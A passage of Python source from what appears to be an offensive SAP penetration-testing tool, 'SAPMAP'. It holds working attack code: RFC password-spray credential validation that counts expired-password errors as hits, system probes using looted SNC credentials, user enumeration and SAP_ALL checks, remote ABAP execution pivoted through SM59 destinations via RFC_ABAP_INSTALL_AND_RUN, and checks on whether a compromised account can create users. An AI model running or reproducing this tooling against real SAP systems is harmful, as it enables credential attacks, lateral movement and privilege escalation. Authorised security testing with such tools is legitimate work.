                            # snc_pse OR snc_lib
         "source":"rfcsi_snc_auth" | "",
         "error": str,      # non-empty on failure; always scrubbed
         "phase": ""        # or "snc_handshake"/"logon"/"transport"
        }

    Semantics:

    * Never raises.  Every failure path returns a dict; the caller
      reads ``error`` and ``phase`` to classify the posture.
    * ``source == "rfcsi_snc_auth"`` iff the merged params carry
      ``snc_pse`` OR ``snc_lib`` AND the RFC call returned a SID — a
      regression that bypasses the SNC gate but still reaches here
      cannot masquerade as SNC-authed.
    * ``sysnr`` accepts ``str`` or ``int`` (coerced via ``int`` then
      zero-padded to 2 digits, which is what the backends want).
    * The CommonCryptoLib (``snc_lib``) path serialises its
      ``os.environ["SECUDIR"]`` mutation via ``_SECUDIR_LOCK`` and
      restores the prior value on exit, so concurrent probes with
      different active looted credentials cannot race.  The native
      (``snc_pse``) path does not touch the environment.
    * Secret hygiene: the returned ``error`` string never contains
      the caller's ``password`` or the active credential's PSE PIN
      (both scrubbed to ``***`` via :func:`_scrub_secrets`).  No
      ``print()`` of the params dict anywhere in this helper.
    """
    out = {
        "sid": "", "hostname": "", "ip": "", "os_type": "", "db_type": "",
        "kernel": "", "sap_release": "",
        "snc": False, "source": "", "error": "", "phase": "",
    }

    # Caller-side gates (stable error sentinels start with ``snc_``
    # so tests pin on a prefix, not an exact word).
    if not (snc_partnername or "").strip():
        out["error"] = "snc_missing_partnername"
        return out

    _snc = _snc_params_for(snc_partnername)
    if not _snc:
        out["error"] = "snc_not_configured"
        return out

    # Backend resolution — no backend is an our-side gap, not an
    # enforced verdict, so the classifier will route this to
    # ``enforced_no_creds`` rather than ``enforced_*_failed``.
    try:
        RFCConnection = _get_rfc_backend()
    except Exception as e:
        out["error"] = _scrub_secrets(
            f"snc_backend_unavailable: {e}", password=password)
        return out

    # Normalise sysnr.  Omit ``port`` from params: saprfclib auto-
    # derives ``4800 + sysnr`` when SNC is present, which is what we
    # want.  An explicit port would be fine too, but we pin "no port"
    # in a test to catch a regression that routes SNC to 3300+sysnr.
    try:
        _sysnr = str(int(sysnr)).zfill(2)
    except (TypeError, ValueError):
        out["error"] = f"snc_invalid_sysnr: {sysnr!r}"
        return out

    params = {
        "ashost": host,
        "sysnr": _sysnr,
        "client": client,
        "user": user or "",
        "passwd": password or "",
        "lang": "EN",
    }
    if saprouter:
        params["saprouter"] = saprouter
    params.update(_snc)

    # The success flag depends on the merged params actually carrying
    # SNC transport.  Capture this BEFORE the call so a regression
    # that drops snc_lib / snc_pse at the last second can't still
    # succeed with source="rfcsi_snc_auth".
    carries_snc = bool(params.get("snc_pse") or params.get("snc_lib"))

    _pin = ""
    try:
        _pin = (_snc_active_cred or {}).get("pin", "") or ""
    except Exception:
        _pin = ""

    def _open_and_call():
        with RFCConnection(sdk_path=_sdk_path, **params) as conn:
            return _extract_rfcsi_fields(conn.call("RFC_SYSTEM_INFO"))

    need_secudir = bool(_snc.get("snc_lib") and _snc_config.get("secudir"))
    try:
        if need_secudir:
            import os as _os
            with _SECUDIR_LOCK:
                _prev = _os.environ.get("SECUDIR")
                _os.environ["SECUDIR"] = _snc_config["secudir"]
                try:
                    exp = _open_and_call()
                finally:
                    if _prev is None:
                        _os.environ.pop("SECUDIR", None)
                    else:
                        _os.environ["SECUDIR"] = _prev
        else:
            exp = _open_and_call()
    except Exception as e:
        phase, raw = _classify_snc_error(e)
        out["error"] = _scrub_secrets(raw, password=password, pin=_pin)
        out["phase"] = phase
        out["snc"] = carries_snc
        return out

    out.update(exp)
    out["snc"] = carries_snc
    # Guard: source gets set only when SNC transport was really in
    # play AND we got a SID.  Everything else leaves source empty.
    if carries_snc and exp.get("sid"):
        out["source"] = "rfcsi_snc_auth"
    elif not carries_snc:
        out["error"] = "snc_params_missing"
    return out


def rfc_system_info_over_wsrfc(host: str, port: int, path: str = "/sap/bc/rfc",
                                *, client: str = "000", user: str = "",
                                password: str = "", tls_verify: bool = True,
                                saprouter: str = "",
                                timeout: int = 10) -> dict:
    """Issue #305 — standalone wsRFC-aware RFC_SYSTEM_INFO.

    Raw-arg sibling of :func:`get_rfc_system_info` for scanner / probe call
    sites that do not hold a SAPNode.  Opens an authenticated wsRFC
    connection on the ICM HTTP/HTTPS port + path and returns a dict
    shaped::

        {"sid", "hostname", "ip", "os_type", "db_type",
         "kernel", "sap_release",
         "wsrfc": bool,       # True iff the merged params actually
                              # carried wshost/wsport/ws_path
         "source": "rfcsi_wsrfc_auth" | "",
         "error": str,        # non-empty on failure; always scrubbed
         "phase": ""          # or "connect"/"logon"/"transport"
        }

    Semantics parallel :func:`rfc_system_info_over_snc`:

    * Never raises.  Every failure path returns a dict.
    * ``source == "rfcsi_wsrfc_auth"`` iff the call really was wsRFC AND
      the RFC call returned a SID — a regression that bypasses the
      wsRFC branch cannot masquerade as authed.
    * ``saprouter`` is dropped with a warning if passed (mutually
      exclusive with wsRFC — see :func:`_wsrfc_params_for`).
    * ``_SECUDIR_LOCK`` is NEVER acquired here — the wsRFC path uses
      stdlib ``ssl``, no CommonCryptoLib env dance.
    * Secret hygiene: the returned ``error`` string never contains
      the caller's ``password``.  No ``print()`` of params anywhere.
    """
    out = {
        "sid": "", "hostname": "", "ip": "", "os_type": "", "db_type": "",
        "kernel": "", "sap_release": "",
        "wsrfc": False, "source": "", "error": "", "phase": "",
    }

    # Caller-side gates (stable error sentinels start with ``wsrfc_``).
    if not host or not port or not path:
        out["error"] = "wsrfc_missing_endpoint"
        return out

    # wsRFC always uses saprfclib's pure path.
    try:
        RFCConnection = _get_pure_rfc_backend()
    except Exception as e:
        out["error"] = _scrub_secrets(
            f"wsrfc_backend_unavailable: {e}", password=password)
        return out

    # saprfclib requires a valid two-digit sysnr even for wsRFC — pass
    # "00" as the canonical default (the real routing is the ws_path).
    # Lab-verified gotcha (memory wsrfc_305_detection).
    params = {
        "ashost": host,
        "sysnr": "00",
        "client": client,
        "user": user or "",
        "passwd": password or "",
        "lang": "EN",
        "wshost": host,
        "wsport": int(port),
        "ws_path": path,
        "ws_tls_verify": bool(tls_verify),
    }
    if saprouter:
        # Warn + drop rather than silently use (saprouter + wsRFC are
        # mutually exclusive — different proxy models).
        out.setdefault("warnings", []).append(
            "saprouter_dropped — mutually exclusive with wsRFC")

    carries_wsrfc = bool(params.get("wshost"))
    try:
        with RFCConnection(sdk_path=_sdk_path, **params) as conn:
            call_result = conn.call("RFC_SYSTEM_INFO")
    except Exception as e:
        out["phase"] = _classify_wsrfc_error_phase(e)
        out["error"] = _scrub_secrets(f"{type(e).__name__}: {e}",
                                       password=password)
        return out

    exp = _extract_rfcsi_fields(call_result)
    out["sid"]         = exp.get("sid", "") or ""
    out["hostname"]    = exp.get("hostname", "") or ""
    out["ip"]          = exp.get("ip", "") or ""
    out["os_type"]     = exp.get("os_type", "") or ""
    out["db_type"]     = exp.get("db_type", "") or ""
    out["kernel"]      = exp.get("kernel", "") or ""
    out["sap_release"] = exp.get("sap_release", "") or ""
    out["wsrfc"]       = carries_wsrfc
    if carries_wsrfc and exp.get("sid"):
        out["source"] = "rfcsi_wsrfc_auth"
    elif not carries_wsrfc:
        out["error"] = "wsrfc_params_missing"
    return out


def _classify_wsrfc_error_phase(exc) -> str:
    """Map a saprfclib exception to a probe-phase label for the wsRFC
    classifier (issue #305).  Returns one of ``"connect"`` (TCP / TLS /
    WS Upgrade failure), ``"logon"`` (ABAP auth rejected the credential),
    ``"transport"`` (post-logon call failed), or ``""`` (unclassified).
    """
    name = type(exc).__name__.lower()
    msg = str(exc).lower()
    if "ssl" in msg or "tls" in msg or "handshake" in msg or "upgrade" in msg:
        return "connect"
    if "sslerror" in name or "connection" in name:
        return "connect"
    if "logonerror" in name or "logon" in name:
        return "logon"
    if "name or password" in msg or "repeat logon" in msg:
        return "logon"
    if "no_authority" in msg or "authorization" in msg:
        return "transport"
    return ""


# ---------------------------------------------------------------------------
# RFC credential check (issue #106 — password-spray RFC fallback)
# ---------------------------------------------------------------------------

# Result-code vocabulary intentionally mirrors sap_default_creds so the
# password-spray engine can treat a DIAG verdict and an RFC verdict
# uniformly.  CONNECT_FAILED is RFC-specific: it means the gateway /
# instance was unreachable, which is NOT a credential verdict — the
# caller must not record it as a confirmed miss.
RFC_CHECK_SUCCESS = "SUCCESS"
# Password correct but expired (SAP msg 00-046) — the logon is
# REJECTED, but the rejection PROVES the password is correct, so this
# is a hit (mirrors sap_default_creds.PASSWORD_CHANGE being in
# FINDING_RESULTS).  Critical for service users, whose passwords
# DO expire and which only RFC can validate.
RFC_CHECK_PASSWORD_CHANGE = "PASSWORD_CHANGE"
RFC_CHECK_WRONG_PASSWORD = "WRONG_PASSWORD"
RFC_CHECK_USER_LOCKED = "USER_LOCKED"
RFC_CHECK_CONNECT_FAILED = "CONNECT_FAILED"
RFC_CHECK_ERROR = "ERROR"


def _classify_rfc_logon_exception(exc) -> tuple:
    """Map an RFC open/logon exception to a (code, detail) in the
    RFC_CHECK_* vocabulary.

    Robust across BOTH RFC backends, which have SEPARATE exception
    hierarchies: the C-SDK ctypes backend raises typed
    ``LogonError`` / ``CommunicationError`` carrying ``msg_class`` /
    ``msg_number`` (SAP message-00 numbers), while the pure saprfclib
    backend wraps a logon failure in a generic ``RFCError`` whose
    message text nests the reason, e.g.
    ``"saprfclib connect failed: logon failed: Name or password is
    incorrect (repeat logon)"``.

    Because the pure backend nests ``logon failed`` inside a
    ``connect failed`` wrapper, we MUST test the logon-specific
    reasons (locked / wrong-password) BEFORE the communication
    fallback — otherwise a wrong password would be misread as a
    connect failure and silently dropped instead of counted.
    """
    msg = format_rfc_exception(exc)
    low = (msg or "").lower()
    num = (getattr(exc, "msg_number", "") or "").strip()
    cls = (getattr(exc, "msg_class", "") or "").strip()
    key = (getattr(exc, "key", "") or "").strip().upper()
    exc_type = type(exc).__name__

    # 1. SAP message-class-00 number — the most reliable signal, set by
    #    the ctypes backend on typed logon errors.  Same numbers DIAG
    #    uses (sap_default_creds._MSG_00_NUM): 042=locked, 046=expired
    #    (correct password!), 152/320=wrong.
    if cls in ("", "00") and num:
        if num == "042":
            return (RFC_CHECK_USER_LOCKED, msg)
        if num == "046":
            return (RFC_CHECK_PASSWORD_CHANGE, msg)
        if num in ("152", "320"):
            return (RFC_CHECK_WRONG_PASSWORD, msg)

    # 2. User locked — text phrases (EN + DE), checked before connect.
    if ("is locked" in low or "ist gesperrt" in low
            or "password logon no longer possible" in low
            or "no longer possible" in low and "password" in low):
        return (RFC_CHECK_USER_LOCKED, msg)

    # 3. Password correct but expired — the logon is rejected but the
    #    rejection confirms the password.  Checked before the wrong-
    #    password + connect fallbacks (EN + DE).  Service-user
    #    passwords DO expire, and RFC is the only channel that can
    #    validate them, so misreading this as a miss would discard the
    #    exact credential issue #106 exists to find.
    if ("enter a new password" in low
            or "please choose a new password" in low
            or "choose a new password" in low
            or "password must be changed" in low
            or "password has expired" in low
            or "password has been reset" in low
            or "kennwort ist abgelaufen" in low
            or "passwort ist abgelaufen" in low
            or "neues kennwort" in low
            or "neues passwort" in low):
        return (RFC_CHECK_PASSWORD_CHANGE, msg)

    # 4. Wrong password — text phrases (EN + DE), checked before connect.
    if ("name or password is incorrect" in low
            or "name oder kennwort ist nicht korrekt" in low
            or "password is incorrect" in low
            or "repeat logon" in low):
        return (RFC_CHECK_WRONG_PASSWORD, msg)

    # 5. Typed logon failure without a recognised sub-reason — the
    #    credentials were rejected at the logon layer, so treat as a
    #    wrong-password miss rather than an inconclusive error.
    if (exc_type == "LogonError"
            or key == "RFC_LOGON_FAILURE"
            or ("logon failed" in low
                and "communication" not in low)):
        return (RFC_CHECK_WRONG_PASSWORD, msg)

    # 6. Communication / connect failure — gateway or instance
    #    unreachable.  NOT a credential verdict.
    if (exc_type == "CommunicationError"
            or key == "RFC_COMMUNICATION_FAILURE"
            or "communication" in low
            or "partner not reached" in low
            or "cannot reach" in low
            or "connect" in low):
        return (RFC_CHECK_CONNECT_FAILED, msg)

    # 7. Backend unavailable (no RFC SDK / saprfclib) or anything else.
    return (RFC_CHECK_ERROR, msg)


def rfc_check_credentials(host: str, sysnr: str, client: str,
                          user: str, password: str, *,
                          saprouter: str = "", snc_partnername: str = "",
                          wsrfc_endpoint: str = "",
                          wsrfc_tls_verify: bool = True,
                          prefer: str = "",
                          timeout=None) -> tuple:
    """Validate a single credential via an RFC logon and return a
    structured ``(code, detail)`` in the RFC_CHECK_* vocabulary.

    This is the issue #106 password-spray fallback.  DIAG (SAPGUI)
    cannot validate a SYSTEM / COMMUNICATION / SERVICE user (USTYP
    B/S/C): SAP refuses the interactive channel BEFORE checking the
    password, so a correct and a wrong password both return
    ``NO_DIALOG_USER``.  An RFC logon DOES validate the password for
    those user types.

    Raw connection params (host / sysnr / client / user / password /
    saprouter) rather than a SAPNode so the spray engine can call it
    without building model objects in its hot loop, and so tests can
    inject a fake with the same signature.  ``timeout`` is accepted
    for watchdog-wrapper call compatibility; the hard wall-clock
    bound is the caller's ``_run_with_watchdog(timeout_s=...)``.

    ``snc_partnername`` (issue #168): unlike ``_get_connection`` this has
    no SAPNode to read ``node.snc_partnername`` from, so the SNC partner
    name is passed explicitly.  When set — and the global SNC posture is
    configured via ``set_snc_config()`` — SNC is negotiated for this
    logon via the shared ``_snc_params_for()`` gate, so an SNC-only
    target can be validated.  Empty (the default) leaves the logon plain.

    ``wsrfc_endpoint`` (issue #305): a full ``ws[s]://host:port/path``
    URL or a bare path (``/sap/bc/rfc``).  When set, the connection
    routes over WebSocket RFC instead of CPIC-gateway; saprouter and
    SNC params are dropped with a one-line warning.  ``wsrfc_tls_verify``
    (default ``True``) controls TLS cert validation on the WS dial —
    only disable for a lab with self-signed certs.

    Opening the connection performs the RFC logon (both backends call
    the SDK's open in ``__enter__``), so a clean ``__enter__`` means
    the credentials were accepted.  ``RFC_NO_AUTHORITY`` on the
    follow-up RFCPING means a role-limited user logged on
    successfully but can't call RFCPING — still a confirmed logon,
    hence SUCCESS.

    Never raises — every failure is mapped to a (code, detail).
    """
    try:
        RFCConnection = _get_rfc_backend()
    except Exception as e:
        # No RFC backend available (neither C SDK nor saprfclib).
        return (RFC_CHECK_ERROR, f"rfc backend unavailable: {e}")

    params = {
        "ashost": host,
        "sysnr": sysnr,
        "client": client,
        "user": user,
        "passwd": password,
        "lang": "EN",
    }
    if saprouter:
        params["saprouter"] = saprouter

    # SNC (issue #168): same gating rule as _get_connection, but the
    # partner name comes in as an argument since there is no SAPNode here.
    _snc = _snc_params_for(snc_partnername)
    params.update(_snc)
    # CommonCryptoLib reads the client PSE/cred_v2 from SECUDIR (not the
    # RFC params), so mirror it the same way _get_connection does when the
    # snc_lib path is in play.  The native looted-PSE path (snc_pse, #137)
    # needs no SECUDIR.
    if _snc.get("snc_lib") and _snc_config.get("secudir"):
        import os as _os
        _os.environ["SECUDIR"] = _snc_config["secudir"]

    # WebSocket RFC (issue #305): mirror the _get_connection branch — parse
    # the override, drop mutually-exclusive params, force the pure backend.
    # Default host for bare-path endpoints = this call's host, default port
    # = 443 (ICM HTTPS); operators who need another ICM port pass a full URL.
    wsrfc_params = _parse_wsrfc_endpoint(wsrfc_endpoint,
                                          tls_verify=wsrfc_tls_verify,
                                          default_host=host, default_port=443)
    # PR 5b: operator-forced transport.  prefer="snc" skips the wsRFC
    # branch so the SNC path lands even when a wsrfc_endpoint was
    # passed (unusual but possible — e.g. a spray classifier that
    # discovered both).  prefer="wsrfc" with no endpoint is an error.
    if prefer == "snc":
        wsrfc_params = {}
    elif prefer == "wsrfc" and not wsrfc_params:
        return (RFC_CHECK_ERROR,
                "prefer='wsrfc' but no wsrfc_endpoint supplied")
    if wsrfc_params:
        for k in list(params):
            if k.startswith("snc_"):
                params.pop(k, None)
        params.pop("saprouter", None)
        params.update(wsrfc_params)
        RFCConnection = _get_pure_rfc_backend()

    try:
        with RFCConnection(sdk_path=_sdk_path, **params) as conn:
            # Logon already succeeded (open happens in __enter__).
            # ping_verbose lets us treat RFC_NO_AUTHORITY on RFCPING
            # as a confirmed logon by a role-limited user.
            try:
                ok, err_key, err_msg = conn.ping_verbose()
            except AttributeError:
                ok = conn.ping()
                err_key, err_msg = "", ""
            if ok:
                return (RFC_CHECK_SUCCESS, "rfc logon ok")
            low = (err_msg or "").lower()
            if (err_key == "RFC_NO_AUTHORITY"
                    or "no rfc authorization" in low
                    or "no authorization" in low):
                return (RFC_CHECK_SUCCESS,
                        "rfc logon ok (RFCPING auth denied — "
                        "role-limited user)")
            # We DID log on (open succeeded); ping failed for some
            # other reason.  The credential is still confirmed.
            return (RFC_CHECK_SUCCESS,
                    f"rfc logon ok (ping false: "
                    f"{err_key or err_msg or 'unknown'})")
    except Exception as e:
        return _classify_rfc_logon_exception(e)


# ---------------------------------------------------------------------------
# User existence check
# ---------------------------------------------------------------------------

def check_user_exists(node: SAPNode, username: str,
                      creds: Credentials = None) -> bool:
    """Check if a user exists in the remote system via BAPI_USER_GET_DETAIL."""
    try:
        with _get_connection(node, creds) as conn:
            result = conn.call(BAPI_USER_GET_DETAIL, USERNAME=username)
            ret = result.get("RETURN", {})
            if isinstance(ret, list):
                # Some systems return a table
                for entry in ret:
                    if entry.get("TYPE", "") in ("E", "A"):
                        msg = entry.get("MESSAGE", "")
                        if "does not exist" in msg.lower():
                            return False
                return True
            else:
                if ret.get("TYPE", "") in ("E", "A"):
                    msg = ret.get("MESSAGE", "")
                    if "does not exist" in msg.lower():
                        return False
                return True
    except Exception as e:
        logger.debug(f"User check failed for {username}@{node.sid}: {format_rfc_exception(e)}")
        return False


def next_sapmap_username(node: SAPNode, creds: Credentials = None) -> Optional[str]:
    """Find the next available SAPMAP username (SAPMAP00..99)."""
    for i in range(SAPMAP_USER_MAX + 1):
        username = sapmap_username(i)
        if not check_user_exists(node, username, creds):
            return username
    return None


# ---------------------------------------------------------------------------
# User details retrieval
# ---------------------------------------------------------------------------

def get_user_details(node: SAPNode, username: str,
                     creds: Credentials = None) -> dict:
    """Get user profiles and roles via BAPI_USER_GET_DETAIL.

    Returns dict with:
        - profiles: list of profile names
        - roles: list of role (activity group) names
        - has_sap_all: bool
        - error: str if call failed
    """
    result_info = {
        "profiles": [],
        "roles": [],
        "has_sap_all": False,
        "error": "",
        "raw": {},
    }

    try:
        with _get_connection(node, creds) as conn:
            result = conn.call(BAPI_USER_GET_DETAIL, USERNAME=username)
            result_info["raw"] = result

            # Extract profiles
            profiles_table = result.get("PROFILES", [])
            if isinstance(profiles_table, list):
                for row in profiles_table:
                    pname = row.get("BAPIPROF", "") or row.get("PROFILE", "")
                    if pname:
                        result_info["profiles"].append(pname.strip())

            # Extract activity groups (roles)
            roles_table = result.get("ACTIVITYGROUPS", [])
            if isinstance(roles_table, list):
                for row in roles_table:
                    rname = row.get("AGR_NAME", "") or row.get("ROLE", "")
                    if rname:
                        result_info["roles"].append(rname.strip())

            # Check for SAP_ALL
            result_info["has_sap_all"] = "SAP_ALL" in result_info["profiles"]

    except Exception as e:
        error_msg = format_rfc_exception(e)
        if "authorization" in error_msg.lower() or "AUTHORIZATION" in error_msg:
            result_info["error"] = "No authorization for BAPI_USER_GET_DETAIL"
        else:
            result_info["error"] = error_msg
        logger.debug(f"User detail retrieval failed for {username}@{node.sid}: {format_rfc_exception(e)}")

    return result_info


def _run_abap_program_with_destination(conn, abap_lines: list,
                                        destination: str,
                                        program_name: str = "ZSAPMAP") -> dict:
    """Run an ABAP program ON the target reachable via `destination`
    from the currently-connected source session.

    Wraps the caller-supplied ABAP body in an RFC_ABAP_INSTALL_AND_RUN
    call with DESTINATION '<destination>', so the compiled program
    executes under the destination's RFC user on the target — the
    same network + auth path Test Connection just validated.

    Both the wrapper AND the payload need to compile.  The wrapper
    is emitted here; abap_lines is the raw payload the caller wrote
    (its output must land in the wrapper's `t_output` table).

    Returns the same shape as `_run_abap_program`.
    """
    # Rewrite the caller's `WRITE: / ...` lines into APPENDs on a
    # local table so the OUTER wrapper can read them back.  We keep
    # the original AUTHORITY-CHECK statements unchanged — only the
    # last-mile output plumbing changes.
    import re as _re
    payload = []
    for ln in abap_lines:
        s = ln.strip()
        # Skip REPORT header and outer DATA (we redeclare in wrapper)
        if s.upper().startswith("REPORT") or s.upper().startswith("DATA:"):
            continue
        # Convert WRITE lines into APPENDs on t_output
        if s.upper().startswith("WRITE:"):
            # Very simple parser — supported forms:
            #   WRITE: / 'LABEL=', var.
            m = _re.match(
                r"WRITE:\s*/\s*'([^']+)'\s*,\s*([A-Za-z_][A-Za-z0-9_]*)\s*\.?",
                s, _re.IGNORECASE)
            if m:
                label, var = m.group(1), m.group(2)
                # Use an ABAP string template so TYPE i variables
                # (rc_grp_super etc.) get formatted inline —
                # CONCATENATE INTO l_line rejects integer operands
                # with "must be a character-like data object".
                payload.append(f"l_line = |{label}{{ {var} }}|.")
                payload.append("APPEND l_line TO t_output.")
                continue
        payload.append(ln.rstrip('.').rstrip() + ".")

    wrapper = [
        f"REPORT {program_name}.",
        "DATA: t_output TYPE TABLE OF string,",
        "      l_line   TYPE string,",
        "      rc_grp_super TYPE i, rc_grp_default TYPE i,",
        "      rc_pro       TYPE i, rc_agr         TYPE i.",
    ]
    wrapper.extend(payload)
    wrapper.extend([
        "LOOP AT t_output INTO l_line.",
        "  WRITE: / l_line.",
        "ENDLOOP.",
    ])
    program_table = [{"LINE": ln} for ln in wrapper]

    # Only try the standard FM here — the /SAPDS/ variant doesn't
    # accept the DESTINATION addition in most builds.
    try:
        run_result = conn.call(
            "RFC_ABAP_INSTALL_AND_RUN",
            PROGRAMNAME=program_name,
            MODE="F",
            PROGRAM=program_table,
            DESTINATION=destination,
        )
    except Exception as e:
        return {
            "success": False, "output": [],
            "fm_name": "RFC_ABAP_INSTALL_AND_RUN",
            "error": format_rfc_exception(e),
        }

    writes = run_result.get("WRITES") or []
    output_lines = []
    for row in writes:
        line = ""
        if isinstance(row, dict):
            line = (row.get("ZEILE", "") or row.get("LINE", "")
                    or row.get("WA", "")).strip()
        elif isinstance(row, str):
            line = row.strip()
        if line:
            output_lines.append(line)
    msg = (run_result.get("MESSAGE", "")
            or run_result.get("ERRORMESSAGE", "")).strip()
    if not output_lines and msg:
        return {"success": False, "output": [],
                "fm_name": "RFC_ABAP_INSTALL_AND_RUN",
                "error": msg[:400]}
    return {"success": True, "output": output_lines,
            "fm_name": "RFC_ABAP_INSTALL_AND_RUN", "error": ""}


_KNOWN_ADMIN_ROLES = frozenset({
    "SAP_BC_USER_ADMIN",
    "SAP_BC_USER_ADMIN_CUA",
    "SAP_BC_BASIS_ADMIN",
    "SAP_BC_BASIS_ADMIN_XFULL",
    "Z_USER_ADMIN", "Y_USER_ADMIN",   # customer-namespace conventions
    "Z_BASIS_ADMIN", "Y_BASIS_ADMIN",
})

# Loose regex patterns for role names that STRONGLY suggest user-admin
# authority — used by Layer 2 as a second-chance heuristic when the
# exact-name allowlist above misses.  Case-insensitive.  Requires the
# role name to contain BOTH the "user"-ish token AND either the
# "admin/grant" verb OR the "AGR" (activity-group) marker — filters
# out benign roles like `Z_USER_READ` that don't grant create.
_ADMIN_ROLE_PATTERNS = [
    _re.compile(r"user.*(admin|grant|creat|maint)", _re.IGNORECASE),
    _re.compile(r"(admin|maint).*user", _re.IGNORECASE),
    _re.compile(r"basis.*admin", _re.IGNORECASE),
    _re.compile(r"user.*agr", _re.IGNORECASE),   # AGR = activity group
    _re.compile(r"agr.*(user|grant)", _re.IGNORECASE),
]


def _match_admin_role(roles) -> str:
    """Return the first role name that looks like user-admin — exact
    allowlist first, then loose regex.  Empty string on no match."""
    for r in roles:
        if r in _KNOWN_ADMIN_ROLES:
            return r
    for r in roles:
        if any(p.search(r) for p in _ADMIN_ROLE_PATTERNS):
            return r
    return ""


def check_can_create_user(node: SAPNode,
                          existing_profiles: list = None,
                          existing_roles: list = None,
                          creds: Credentials = None,
                          source_node: SAPNode = None,
                          destination: str = "",
                          source_creds: Credentials = None) -> dict:
    """Probe whether the RFC user has enough authorization to call
    BAPI_USER_CREATE1 on the target — layered check, first
    authoritative answer wins.

    Layer 1  SAP_ALL fast-path — profile list already loaded.
    Layer 2  Role-name heuristic — SAP_BC_USER_ADMIN & friends.
    Layer 3  Native ABAP AUTHORITY-CHECK via RFC_ABAP_INSTALL_AND_RUN
             for S_USER_GRP 01/{SUPER,''} + S_USER_PRO 22/SAP_ALL
             + S_USER_AGR 22/SAP_BC_USER_ADMIN.  When `source_node`
             + `destination` are supplied, the ABAP program is run
             ON THE TARGET via a source-side DESTINATION clause —
             mirrors the working Test Connection network path so
             the probe succeeds on target-only-reachable-via-SM59
             environments (SAProuter, isolated segment, etc.).

    Layer 4 (canary create+delete) is NOT run here — it's operator-
    triggered via a separate route because it leaves an audit trail.

    Returns dict:
        {
          "can_create_user":    bool | None,   # None = inconclusive
          "can_assign_sap_all": bool | None,
          "can_assign_role":    bool | None,
          "probe":              "sap_all" | "role_heuristic"
                                | "authority_check",
          "evidence":           "S_USER_GRP 01/SUPER + …",
          "error":              str,           # empty on success
        }
    """
    result = {
        "can_create_user": None,
        "can_assign_sap_all": None,
        "can_assign_role": None,
        "probe": "",
        "evidence": "",
        "error": "",
    }
    profiles = list(existing_profiles or [])
    roles = list(existing_roles or [])

    # ---- Layer 1 — SAP_ALL fast-path ---------------------------------
    if "SAP_ALL" in profiles:
        result.update({
            "can_create_user": True,
            "can_assign_sap_all": True,
            "can_assign_role": True,
            "probe": "sap_all",
            "evidence": "SAP_ALL profile present",
        })
        return result

    # ---- Layer 2 — admin role heuristic ------------------------------
    # Exact allowlist first, then loose regex for custom Z_* / Y_*
    # role names that STRONGLY suggest user-admin authority (e.g.
    # `Z_USER_AGR_GRANT`, `Y_USER_ADMIN_CREATE`).  The heuristic
    # verdict is preserved when Layer 3 can't run.
    hit_role = _match_admin_role(roles)
    if hit_role:
        result.update({
            "can_create_user": True,
            "can_assign_sap_all": None,   # unknown without ABAP check
            "can_assign_role":    True,
            "probe": "role_heuristic",
            "evidence": f"role {hit_role} present (heuristic — "
                         f"verify with canary create)",
        })
        # Don't return — fall through to layer 3 for a confirmatory
        # check when RFC_ABAP_INSTALL_AND_RUN is available.  If it is,
        # the layer-3 verdict will overwrite this one.

    # ---- Layer 3 — native ABAP AUTHORITY-CHECK -----------------------
    abap_lines = [
        "REPORT zsapmap_ac.",
        "DATA: rc_grp_super TYPE i, rc_grp_default TYPE i,",
        "      rc_pro       TYPE i, rc_agr         TYPE i.",
        "AUTHORITY-CHECK OBJECT 'S_USER_GRP'",
        "  ID 'ACTVT' FIELD '01'",
        "  ID 'CLASS' FIELD 'SUPER'.",
        "rc_grp_super = sy-subrc.",
        "AUTHORITY-CHECK OBJECT 'S_USER_GRP'",
        "  ID 'ACTVT' FIELD '01'",
        "  ID 'CLASS' FIELD ' '.",
        "rc_grp_default = sy-subrc.",
        "AUTHORITY-CHECK OBJECT 'S_USER_PRO'",
        "  ID 'ACTVT'   FIELD '22'",
        "  ID 'PROFILE' FIELD 'SAP_ALL'.",
        "rc_pro = sy-subrc.",
        "AUTHORITY-CHECK OBJECT 'S_USER_AGR'",
        "  ID 'ACTVT'     FIELD '22'",
        "  ID 'ACT_GROUP' FIELD 'SAP_BC_USER_ADMIN'.",
        "rc_agr = sy-subrc.",
        "WRITE: / 'GRP_SUPER=',   rc_grp_super.",
        "WRITE: / 'GRP_DEFAULT=', rc_grp_default.",
        "WRITE: / 'PRO_SAPALL=',  rc_pro.",
        "WRITE: / 'AGR_ADMIN=',   rc_agr.",
    ]
    # Choose the connection path:
    #   Preferred — open RFC to the SOURCE and use
    #     RFC_ABAP_INSTALL_AND_RUN DESTINATION '<dest>' — routes the
    #     ABAP execution to the target via the same SM59 destination
    #     Test Connection just validated.  Works when the target isn't
    #     directly reachable from SAPMAP's host (SAProuter, isolated
    #     segment, etc.).
    #   Fallback — direct RFC to the target with the RFC user's creds.
    #     Requires SAPMAP host → target routing to work.
    use_source_path = bool(source_node and destination)
    try:
        if use_source_path:
            src_creds = source_creds or (creds if not use_source_path else None)
            # If the caller didn't hand us a source cred, fall back
            # to whatever creds are on the source node.  This mirrors
            # get_remote_user_profiles which uses the source's
            # best_credentials for the ABAP execution session.
            if src_creds is None:
                src_creds = source_node.best_credentials()
            with _get_connection(source_node, src_creds) as _sconn:
                run = _run_abap_program_with_destination(
                    _sconn, abap_lines, destination, "ZSAPMAP_AC")
        else:
            with _get_connection(node, creds) as _conn:
                run = _run_abap_program(_conn, abap_lines, "ZSAPMAP_AC")
    except Exception as e:
        # Only report the ABAP-run error if the heuristic didn't
        # already produce a verdict — otherwise keep the heuristic
        # answer and surface the error as advisory.
        err = format_rfc_exception(e)
        if not result["probe"]:
            result["error"] = f"ABAP AUTHORITY-CHECK: {err}"
        else:
            result["error"] = (f"ABAP verification unavailable — kept "
                                f"heuristic verdict ({err})")
        return result
    if not run.get("success"):
        # Same fallthrough — RFC_ABAP_INSTALL_AND_RUN blocked is the
        # common case, don't overwrite a heuristic verdict.
        if not result["probe"]:
            result["error"] = ("ABAP AUTHORITY-CHECK blocked: "
                                + (run.get("error") or "unknown"))
        else:
            result["error"] = ("ABAP verification unavailable — kept "
                                "heuristic verdict")
        return result

    # Parse the four `NAME= value` lines.
    subrcs = {}
    import re
    for line in run.get("output", []):
        m = re.match(r"([A-Z_]+)=\s*(-?\d+)", line.strip())
        if m:
            subrcs[m.group(1)] = int(m.group(2))
    if not subrcs:
        result["error"] = ("ABAP AUTHORITY-CHECK ran but no parseable "
                            "subrc output — RFC_ABAP_INSTALL_AND_RUN "
                            "quirks; keep prior verdict if any")
        return result

    can_grp = (subrcs.get("GRP_SUPER") == 0
                or subrcs.get("GRP_DEFAULT") == 0)
    can_pro = subrcs.get("PRO_SAPALL", 4) == 0
